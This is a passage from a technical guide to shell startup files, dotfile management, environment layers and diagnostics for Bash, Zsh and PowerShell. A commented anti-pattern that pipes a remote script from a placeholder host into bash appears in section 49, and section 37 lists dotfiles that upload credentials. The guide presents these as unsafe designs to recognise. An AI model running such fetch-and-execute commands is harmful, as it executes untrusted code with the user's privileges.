API_ENDPOINT=https://example.invalid
API_TOKEN=<set-via-secret-manager>
```

This template is a **secret-free** data file, not advice to store real tokens in repos. Some apps use `.env` files with dedicated parsers, yet **never auto-source unverified `.env` files** as Bash scripts.

In CI, use the platform's secret manager and inject variables only into steps that need them; avoid printing tokens via `env`, `set`, trace mode, or error logs.

## 36. File Permissions and Trust Boundaries of Startup Scripts

A startup file is **code executed by the shell**. If the file or a parent directory is writable by untrusted users, starting a shell can run someone else's code with the current account's privileges.

Read-only inspection on Unix:

```bash
# Inspect metadata only; alters no permissions.
ls -ld -- "$HOME"
ls -l -- "$HOME/.bashrc" "$HOME/.bash_profile" 2>/dev/null || :
```

Pay attention to ownership and permissions of:

1. Target dotfiles in `HOME`.
2. Every symlink and path component leading to the repo.
3. Directories containing the repository and working tree.
4. Scripts/modules sourced or imported by dotfiles.
5. Binary directories added to `PATH`.

Never source files from downloads directories, unfamiliar repos, writable shares, or paths determined by untrusted environments. On Windows, checking ACLs/trust on profiles and modules is equally critical, not just Unix mode bits.

## 37. Dotfiles from the Internet Are Code: Review Before Running

An unfamiliar dotfiles repository might contain:

- `curl ... | sh` or code fetching more files at shell startup.
- Auto-update commands for plugins/themes on every terminal open.
- Hooks overriding `PATH` to prioritize arbitrary executables.
- Commands reading and uploading environments, SSH keys, or cloud credentials.
- `eval`/`Invoke-Expression` on untrusted data.
- Commands altering terminal modes, deleting files, or spawning background processes.

**Never run a "one-line bootstrap" from an unreviewed repo** just because it looks like personal settings. Inspect diffs, check where code is sourced/imported, restrict permissions, pin dependencies where needed, and test in an isolated environment.

Likewise, plugin managers for Bash/Zsh/PowerShell can download code executed at startup. Control sources, versions, and update mechanisms so shell profiles cannot change outside review.

## 38. Differences Among User, Project, and Host-Local Configurations

A manageable layout:

| Layer | Example contents | Recommended location |
|---|---|---|
| Shared/user portable | Simple aliases, safe defaults | Dotfiles Git repo |
| OS-specific | `PATH`, executable paths, shell module availability | Per-OS subfolder |
| Host-specific | Monitor names, personal workspace paths | Uncommitted local override |
| Project-specific | Tool versions, build variables, lint settings | Project repo or tool config |
| Secret-specific | Tokens, passwords, private keys | Secret manager/credential store |
| Machine/system | Service units, OS policies | Configuration management/deployment |

Never hardcode `/Users/alice`, `C:\Users\alice`, or `/home/alice` across machines. Use runtime-appropriate user home sources and override only when needed.

**Never assume every project-local config is safe.** A file auto-sourced when `cd`ing into a repository can turn opening an untrusted folder into code execution. If using per-directory environment tools, verify explicit approval/trust mechanisms.

## 39. Finding the Exact Root Cause When Two Shell Sessions Differ

When terminal A finds an executable yet terminal B, cron, or CI cannot, inspect in order:

1. **Process launcher:** did a terminal, SSH, CI runner, or service manager start the process?
2. **Shell/executable:** Bash, Zsh, PowerShell, or another shell? Which version?
3. **Startup mode:** login/interactive/no-profile and related flags.
4. **Home/config root:** do `HOME`/`USERPROFILE`/`$PROFILE`/`XDG_CONFIG_HOME` match the expected account?
5. **Environment snapshot:** what is the actual `PATH` inside the **failing process**?
6. **Startup code:** which files exist, get read, and have guards skipping sections?
7. **Command resolution:** is there alias/function/app shadowing or multiple same-named executables?
8. **Application:** does it have its own config overrides, working directory, or cache?

Do not edit all profiles at once. One edit may hide symptoms in a test session while creating harder-to-trace bugs in another service.

## 40. Bash: Read-Only Inspection Snippet Before Editing Profiles

```bash
printf 'BASH_VERSION=%s\n' "$BASH_VERSION"
printf 'HOME=<%s>\n' "$HOME"
printf 'Flags=<%s>\n' "$-"
printf 'PATH=<%s>\n' "$PATH"

case $- in
  *i*) printf 'Interactive: yes\n' ;;
  *)   printf 'Interactive: no\n' ;;
esac

if shopt -q login_shell; then
  printf 'Login shell: yes\n'
else
  printf 'Login shell: no\n'
fi

# Inspect startup path types without executing contents:
for f in "$HOME/.bash_profile" "$HOME/.bash_login" "$HOME/.profile" "$HOME/.bashrc"; do
  if [[ -f $f ]]; then
    printf 'Exists: %s\n' "$f"
  else
    printf 'Missing: %s\n' "$f"
  fi
done
```

This is **state observation**, not proof of which files Bash read: a file existing does not prove it ran, one file may source another, and the shell may have launched with profile-skipping flags.

Inspect command lookup:

```bash
type -a bash
command -v bash
```

`type -a` displays aliases/functions/executables of the same name depending on the shell; `command -v` reports how the shell resolves the command. Do not rely on `which` as an authoritative check for aliases/functions, as it may be an external executable unaware of internal shell state.

## 41. PowerShell: Inventorying Profiles and Inspecting Resolved Commands

```powershell
Write-Output "PowerShell version: $($PSVersionTable.PSVersion)"
Write-Output "Host: $($Host.Name)"
Write-Output "HOME: $HOME"
Write-Output "PATH: $env:PATH"

$profilePaths = @(
    $PROFILE.AllUsersAllHosts
    $PROFILE.AllUsersCurrentHost
    $PROFILE.CurrentUserAllHosts
    $PROFILE.CurrentUserCurrentHost
)

foreach ($path in $profilePaths) {
    [pscustomobject]@{
        Path = $path
        Exists = Test-Path -LiteralPath $path
    }
}

# Command resolution:
Get-Command git -All -ErrorAction SilentlyContinue |
    Select-Object Name, CommandType, Source
```

`Get-Command -All` helps distinguish aliases, functions, cmdlets, and applications when multiple commands share a name. `where.exe` on Windows searches only executable paths per its own rules, not fully replacing `Get-Command`.

A profile **can exist yet not execute** if the process started with `-NoProfile`, the host selected another file, or execution policy blocked the script. On Windows, PowerShell execution policy can govern profile scripts; it is a separate policy layer from OS authorization, and **disabling it machine-wide with `Bypass` just to avoid finding root cause is discouraged**.

## 42. Testing Bash Config in an Isolated Process Without Polluting Your Session

In the same terminal, inspect a child Bash skipping user startup scripts via flags:

```bash
# Print info only from a clean child Bash per --noprofile/--norc flags.
# --noprofile skips login files; --norc skips bashrc.
bash --noprofile --norc -c '
  printf "Child flags=<%s>\n" "$-"
  printf "Child PATH=<%s>\n" "$PATH"
'
```

This is **non-interactive** Bash; if the parent environment sets `BASH_ENV`, Bash can still use that file per its rules. True environment-isolated testing requires controlling input environment, not just passing `--norc`.

Compare against:

```bash
# Non-file-editing example:
bash -c 'printf "Non-login PATH=%s\n" "$PATH"'
bash -lc 'printf "Login PATH=%s\n" "$PATH"'
```

If the two values differ, inspect login startup files. If `bash -c` and CI differ, inspect the environment passed by the CI runner and working directory rather than immediately blaming `~/.bashrc`.

## 43. Testing PowerShell Config in a No-Profile Process

When PowerShell 7 is available:

```powershell
# Examples if the pwsh executable is installed:
# pwsh -NoProfile -NonInteractive -Command '$PSVersionTable.PSVersion'
# pwsh -NoProfile -NonInteractive -Command '$env:PATH'
```

On Windows PowerShell 5.1, the executable is typically `powershell.exe`, not `pwsh`. When running from active PowerShell, adapt examples to the installed runtime and check `$LASTEXITCODE` after native commands.

**Important:** `-NoProfile` does not stop a child PowerShell from inheriting the parent launcher's environment/process settings. Thus, two `-NoProfile` sessions can still have different `PATH` values when spawned from different environments.

In production scripts, verify module/import paths and executable dependencies immediately at launch instead of relying on profiles that may not load.

## 44. Exercise A — Analyzing "Login vs Non-Login" Without Editing Dotfiles

Suppose a user has:

```text
~/.bash_profile:
  export DEMO_MODE=login
  # does not source ~/.bashrc

~/.bashrc:
  alias ll='ls -l'
```

Predict:

| Invocation | `DEMO_MODE` from login profile? | Alias `ll` from bashrc? |
|---|---|---|
| Bash interactive non-login | No, unless inherited from environment | Usually yes |
| Bash interactive login | Yes, if file is read | No, if profile does not source bashrc |
| `bash -c '...'` | Not automatically from login profile | Not automatically from bashrc |
| `bash -lc '...'` | Yes per login rules | Not automatically just for being login |

**Subtlety:** a `DEMO_MODE` already exported in the parent can still appear in the child, even when the child **did not read** the file that originally set it. Hence, checking variable existence **is insufficient** to conclude a startup file ran.

This exercise is scenario analysis; no files need to be created in your real home directory.

## 45. Exercise B — Creating an Isolated "Dotfiles Lab" in Bash

The following exercise creates and cleans up files solely inside **a dedicated temporary directory**, never touching your real `~/.bashrc`:

```bash
(
  umask 077
  lab="$(mktemp -d "${TMPDIR:-/tmp}/dotfiles-lab.XXXXXXXX")" || exit 1

  cleanup() {
    original=$?
    trap - EXIT
    rm -f -- "$lab/repo/bashrc" "$lab/home/.bashrc" || :
    rmdir -- "$lab/repo" "$lab/home" || :
    rmdir -- "$lab" || :
    exit "$original"
  }
  trap cleanup EXIT

  mkdir -- "$lab/repo" "$lab/home" || exit 2
  printf '# demo file; nothing executed\n' > "$lab/repo/bashrc" || exit 3
  ln -s "$lab/repo/bashrc" "$lab/home/.bashrc" || exit 4

  printf 'Source file exists: '
  [[ -f $lab/repo/bashrc ]] && printf 'yes\n' || printf 'no\n'

  printf 'Linked dotfile points to: '
  readlink "$lab/home/.bashrc" || exit 5
)
```

`ln -s` and `readlink` are common Unix utilities; both paths in the example are absolute paths generated by `mktemp`, never starting with a hyphen. Both ends reside inside the private `lab`, and the link points to a lab-owned file.

**Goal:** understand repository source → symlink target → startup file, and why moving the source after linking breaks the link. Do not test `ln -sf` against your real home.

## 46. Exercise C — Distinguishing Process vs Persistent Config in PowerShell

```powershell
$before = [Environment]::GetEnvironmentVariable(
    'DEMO_SHELL_CONFIG',
    'Process'
)

try {
    $env:DEMO_SHELL_CONFIG = 'current-process-only'

    Write-Output "Process value=$env:DEMO_SHELL_CONFIG"
    Write-Output "Process via API=$([Environment]::GetEnvironmentVariable('DEMO_SHELL_CONFIG', 'Process'))"
}
finally {
    [Environment]::SetEnvironmentVariable(
        'DEMO_SHELL_CONFIG',
        $before,
        'Process'
    )
}
```

The exercise modifies only the **current PowerShell process's** environment and restores it. It does not alter User/Machine environments or profile files.

If a child PowerShell is spawned between those two steps, it can inherit the new value; children started earlier do not auto-update. This explains why changing the User `PATH` Registry value does not make every open terminal tab immediately see the new `PATH`.

## 47. Exercise D — Distinguishing Terminal Configuration from Shell Configuration

Given these scenarios:

1. User changes monospace font and background color in terminal settings.
2. User adds `alias ll='ls -l'` to `~/.bashrc`.
3. User sets `APP_MODE=production` in a systemd service unit.
4. User sets a Git command option in `~/.gitconfig`.
5. User edits User `PATH` in Windows environment settings.

Classify them:

| Change | Who reads / applies it? | Need restart or new process? |
|---|---|---|
| Terminal font/colors | Terminal emulator | Depends on terminal/settings reload |
| Bash alias | Interactive Bash reading bashrc | Usually open new shell or source safely |
| Service env | systemd when starting service | Usually reload/restart per procedure |
| Git option | Git when loading configuration | Depends on invocation and precedence |
| Windows User `PATH` | Windows session/process launcher | New process/session refresh to receive |

Key takeaway: **one tool does not consume another tool's configuration merely because both run inside the same terminal**.

## 48. Diagnostic Table: Fix the Right Layer Instead of Trying Every Dotfile

| Symptom | Cause to check | Remediation |
|---|---|---|
| Terminal sees alias, CI does not | Alias created only in interactive profile | Script invokes explicit executable/imported function |
| `bash -c` lacks variable, `bash -lc` has it | Login startup differs from non-login | Declare environment at launcher if script needs it |
| New `~/.bash_profile` drops old variables | Bash reads only first user login file | Inspect old `.profile` and source intentionally |
| `~/.bashrc` prints banner breaking JSON | Startup script has stdout side effect | Never log to stdout in auto-loaded code |
| New shell takes seconds to open | Plugins/downloads/network calls in startup | Move heavy tasks out of profile |
| `TERM`/`stty` errors in CI | Interactive code runs in non-interactive session | Guard interactive/TTY checks |
| `zsh -c` is slow | `~/.zshenv` contains heavy code | Keep `.zshenv` minimal |
| User's Bash profile does not affect systemd | Service does not auto-read shell profiles | Use service unit/launcher config |
| macOS GUI app cannot see `PATH` | `launchd`/GUI environment differs from shell | Configure launcher/app appropriately |
| New Windows terminal still has old `PATH` | Parent launcher has not refreshed environment | Check process ancestry/restart properly |
| PowerShell profile does not run | `-NoProfile`, host path, or policy | Check `$PROFILE`, host, and policy |
| Windows PowerShell has module, `pwsh` does not | Profile paths/runtimes/module dirs differ | Import module per runtime and dependencies |
| Git has different config than terminal | App config and precedence differ | Inspect Git scopes/flags/environment |
| Tool found from unexpected path | New `PATH` entry prioritizes same-named tool | Check `type -a`/`Get-Command -All` |
| `PATH` grows longer over time | Bootstrap repeats appends multiple times | Deduplicate; make setup idempotent |
| Symlinks in home break | Source repo was moved/deleted | Restore source or re-link safely |
| Profile runs on only one OS | Hardcoded Unix/Windows paths/syntax | Split configs by OS and guard availability |
| Secret exposed in Git history | Token was previously committed | Revoke/rotate secret and scrub history per policy |
| New shell reports dotfile error | Syntax error, missing module, bad source file | Test in child/backup rollback |
| Editing `/etc/environment` like Bash fails | File has non-shell parser | Follow login manager's format |
| `.env` sourced and runs unexpected code | Data file treated as shell script | Use trusted parser; never source untrusted inputs |
| History contains tokens | Secret typed directly on command line | Use secret manager and minimize logging |
| Changing terminal theme leaves `PATH` unchanged | Two different configuration layers | Edit environment of the target launcher |

**Diagnostic strategy:** identify *which process needs to change* → ask who creates that process → find which files/mechanisms it actually reads → check precedence and permissions → edit at the narrowest scope → spawn a new process → verify results.

## 49. Anti-Patterns to Avoid in Startup Files

The snippets below are solely to **recognize unsafe designs**, never to copy into profiles:

```bash
# Append configuration every time a terminal opens:
# echo 'export PATH=...' >> "$HOME/.bashrc"

# Load unverified code from external source when opening shell:
# curl -s https://untrusted.example/script.sh | bash

# Put directory writable by others at the front of PATH:
# export PATH="/some/shared/writable:$PATH"

# Print banner to stdout even when shell runs scripts:
# printf 'Welcome!\n'

# Change caller's working directory outside contract:
# cd /some/workdir
```

In PowerShell, matching anti-patterns include auto-running `Invoke-Expression` on data downloaded from the Internet, editing machine-wide `PATH` inside a current-user profile, or writing machine-readable output with `Write-Host`.

How to improve:

- Place interactive code behind an interactive guard.
- Put script dependencies inside the script/module itself or job configuration.
- Avoid network updates at shell startup unless explicitly requested.
- Never turn startup files into installers re-running every session.
- Avoid unintended global shell options, traps, directory changes, process creation, and output.
- Control source/import paths and ownership/permissions.

## 50. "Review First, Change Later" Dotfile Deployment Workflow

A deployment checklist usable by individuals or teams:

| Phase | What must be verified | If wrong |
|---|---|---|
| Inventory | Shell, host, version, OS, target files | Do not deploy |
| Scope | User, process, or OS service change? | Change config target |
| Trust review | Source code, plugins, imports, secrets | Block deployment |
| Compatibility | Valid Bash/Zsh/PowerShell syntax | Split config by runtime |
| Syntax/static checks | Parser tests in matching environment | Fix first |
| Backup/rollback | Prior copy and restoration plan exist | Prepare first |
| Dry run | Exact files/links to be touched are known | Do not write |
| Deploy | Touch only authorized resources | Stop on conflict |
| Smoke test | Open new session, verify command lookup and env | Roll back |
| Ongoing care | Versioning, update plan, host-specific overrides | Review periodically |

With a dotfiles Git repo, changes should undergo diff review and clear policy: files outside management scope (e.g., secrets, others' configs, or IT-managed files) **must never be touched**.

A dotfile installer should support `--dry-run` or printing a plan; if unavailable, verify manually with read-only checks before permitting writes.

## 51. Case Analysis: CLI Found in Terminal Yet Fails from Service

**Hypothetical scenario:** a user installs a CLI in `~/.local/bin`. When opening Bash in a terminal, `command -v reportctl` finds it. A service running under the same username reports "No such file or directory."

**Initial hypotheses:**

- `PATH` was added only inside `~/.bashrc`.
- The service manager does not launch interactive Bash.
- The service has a different `WorkingDirectory`, home, or permissions.
- The executable depends on libraries, runtimes, or an interpreter missing in the service environment.
- Configuration was edited yet the service process was not restarted.

**Ordered investigation:**

1. Confirm the service's process, identity, and active launcher.
2. Confirm the executable is a valid file with execute permissions and compatible interpreter/dependencies.
3. Inspect the **service's actual environment** via OS-supported mechanisms; never log secrets.
4. Compare safely against the terminal's `PATH`.
5. If only `PATH` differs, put the dependency into **service configuration or an explicit executable path**, without forcing the service to source `~/.bashrc`.
6. Apply changes per proper reload/restart procedure.
7. Recheck service status, exit codes, and logs—do not just open a new terminal to test.

**Conclusion:** a terminal finding a CLI does not prove a service launches with the same environment. Edit the right configuration layer.

## 52. Case Analysis: PowerShell Profile Breaks CI Output

**Hypothetical scenario:** `$PROFILE.CurrentUserAllHosts` contains `Write-Output 'Ready'` and `Import-Module`. A CI script running in a profile-loading host emits JSON to stdout, yet `Ready` appears before the JSON, breaking the parser.

**Remediation design:**

- Never print data to the Success stream at the top level of a profile.
- Move interactive messages to an appropriate host/log mechanism, running only when the host needs it.
- Move required `Import-Module` calls into the production script itself; use `-NoProfile` when workflows require an independent environment.
- Never use `Write-Host` to trick parsers; **keep output data schema-compliant** with diagnostics separated.
- Test both with profiles and with `-NoProfile`, on the deployment host/version.

**Lesson:** profile files are startup code capable of unintended side effects. In PowerShell, an unassigned expression or a `Write-Output` emits objects into the Success stream, even if the intent was merely "printing a greeting."

## 53. Final Checklist: Dotfiles and Configuration Boundaries

1. **Identify the consuming program**, rather than judging by a leading dot in a filename.
2. **Distinguish interactive and login** for Bash; do not mix `.bashrc`, `.bash_profile`, and `.profile`.
3. **Do not treat `BASH_ENV` as universal startup**; scope it to Bash/non-interactive per exact conditions.
4. **Zsh has distinct `.zshenv`/`.zprofile`/`.zshrc`**; keep frequently loaded files lightweight.
5. **PowerShell has four profile scopes**; query `$PROFILE` instead of hardcoding paths.
6. **Use `-NoProfile` when scripts need independence**, remembering inherited environment still persists.
7. **Do not rely on aliases/completions to run scripts**; import dependencies explicitly.
8. **Do not treat process environment as machine-wide settings**; only newly spawned children inherit per OS rules.
9. **Services, schedulers, GUI apps, and CI runners have separate launchers**; they do not automatically load shell profiles.
10. **XDG directories are an app convention**, not a rule forced upon every app.
11. **Track only intentionally managed files in Git**; never commit tokens, private keys, or sensitive history.
12. **Check owner/ACL permissions of dotfiles and sourced/imported files**.
13. **Review unfamiliar dotfile repos like executable code**, never running blind one-line bootstraps.
14. **Separate common, OS-specific, host-local, and secrets**; never hardcode home paths.
15. **Never blindly overwrite existing dotfiles**; inventory, back up, review, and keep rollback ready.
16. **Bootstrap idempotently**; never duplicate `PATH` additions or symlinks.
17. **Verify `PATH` and command resolution after edits**; watch for untrusted leading entries.
18. **Avoid slowing startup with network calls** or auto-updating plugins on every shell open.
19. **Keep stdout/profile output clean** to avoid breaking pipelines/remote commands.
20. **Never alter machine-wide env/policies to fix user-local issues** without administrative basis.
21. **Test target shells/hosts/versions** across login, non-login, interactive, non-interactive, CI, and SSH.
22. **Verify with a fresh session**; never assume old processes auto-update variables.
23. **Record change scope and undo steps** before applying major configs.
24. **Never equate "file exists" with "file was loaded"**; observe inside the target process.

## 54. Self-Check Questions and Answer Hints

1. Is a dotfile automatically an operating system configuration?
2. Is an alias in `~/.bashrc` guaranteed to exist when running `bash -c`?
3. How do Bash's "interactive" and "login" axes differ?
4. When both `~/.bash_profile` and `~/.profile` exist, which file does login Bash normally choose?
5. Why can creating a new `~/.bash_profile` make a setting in `~/.profile` disappear?
6. How does `bash -lc` differ from `bash -c` in startup behavior?
7. In what kind of Bash invocation is `BASH_ENV` used?
8. Should `~/.zshenv` run heavy network commands? Why?
9. What contexts are `~/.zprofile` and `~/.zshrc` normally intended for?
10. How many primary scopes does PowerShell's `$PROFILE` have?
11. How does `$PROFILE.CurrentUserAllHosts` differ from `CurrentUserCurrentHost`?
12. Why should you not hardcode PowerShell profile paths across Windows/macOS/Linux?
13. Does `-NoProfile` erase the parent's environment?
14. Are `$env:PATH` and persistent User/Machine `PATH` the same?
15. Why do already-running processes not automatically receive a new `PATH` from the Registry or profile?
16. Is `/etc/environment` an ordinary shell script?
17. Does a systemd service automatically source `~/.bashrc`?
18. Does a terminal theme set a service's `APP_MODE` variable?
19. Where does `XDG_CONFIG_HOME` usually default when unset?
20. Can `XDG_RUNTIME_DIR` be treated as a long-term dotfiles directory?
21. What kinds of data should and should not be stored in a Git dotfiles repo?
22. What bug can symlinked dotfiles hit when the source repo moves?
23. Why should `ln -sf` not be the default installer in a home directory with existing configs?
24. How does idempotency matter for `PATH` and startup snippets?
25. Why can `export PATH="$HOME/.local/bin:$PATH"` pose risks in privileged scripts?
26. What is the difference between backup/rollback and sourcing the active profile file?
27. Why can `Write-Output` in a PowerShell profile break JSON output?
28. If `Get-Command -All` finds two same-named commands, what should you inspect?
29. Why can a macOS GUI app and a Zsh terminal have different `PATH` values?
30. Is a secret once committed to Git safe simply because the file is now deleted?
31. Why should you not automatically source an unvetted `.env` file?
32. How can you tell whether a dotfile exists yet was not loaded?
33. What risks arise from placing a CI-required tool inside a user profile?
34. What must you prepare before migrating dotfiles to a new machine?
35. Classify these edits: terminal font; user `PATH`; systemd service; Git alias.

**Hints:** (1) no; (2) no; (3) user interaction vs login invocation; (4) `.bash_profile`; (5) Bash picks the first file and stops searching; (6) login startup; (7) eligible non-interactive Bash; (8) no, slows all Zsh commands; (9) login and interactive; (10) four; (11) all hosts for user vs current host; (12) paths/hosts/versions vary; (13) no; (14) no; (15) environment snapshot; (16) no; (17) no; (18) no; (19) `$HOME/.config`; (20) no; (21) non-secret configs, avoiding secrets/history; (22) broken links; (23) overwrites data; (24) avoids duplication; (25) command hijacking from writable directories; (26) backup preserves prior state, sourcing executes in current shell; (27) extra output in Success stream; (28) command type, source, and resolution order; (29) different launchers; (30) no, must rotate/revoke and scrub history; (31) sourcing executes code; (32) inspect shell invocation/host, test in child shell and debug at the right layer; (33) hidden dependencies, differing non-interactive/no-profile/host behavior; (34) inventory, secrets check, backup, dry-run, compatibility, rollback; (35) respectively terminal settings, OS user environment, service manager, Git app config.

**Key Takeaway:** Dotfiles are **configurations of the specific programs that choose to read them**, not a magical layer governing the whole operating system. Bash, Zsh, and PowerShell follow different startup rules; services, GUI apps, and CI have their own launchers/environments. Managing dotfiles like source code requires versioning, clear scope, review, avoiding secrets, idempotent bootstrapping, and rollback. A change is correct only when the **target process** actually uses the intended configuration and has been verified in its matching launch environment.
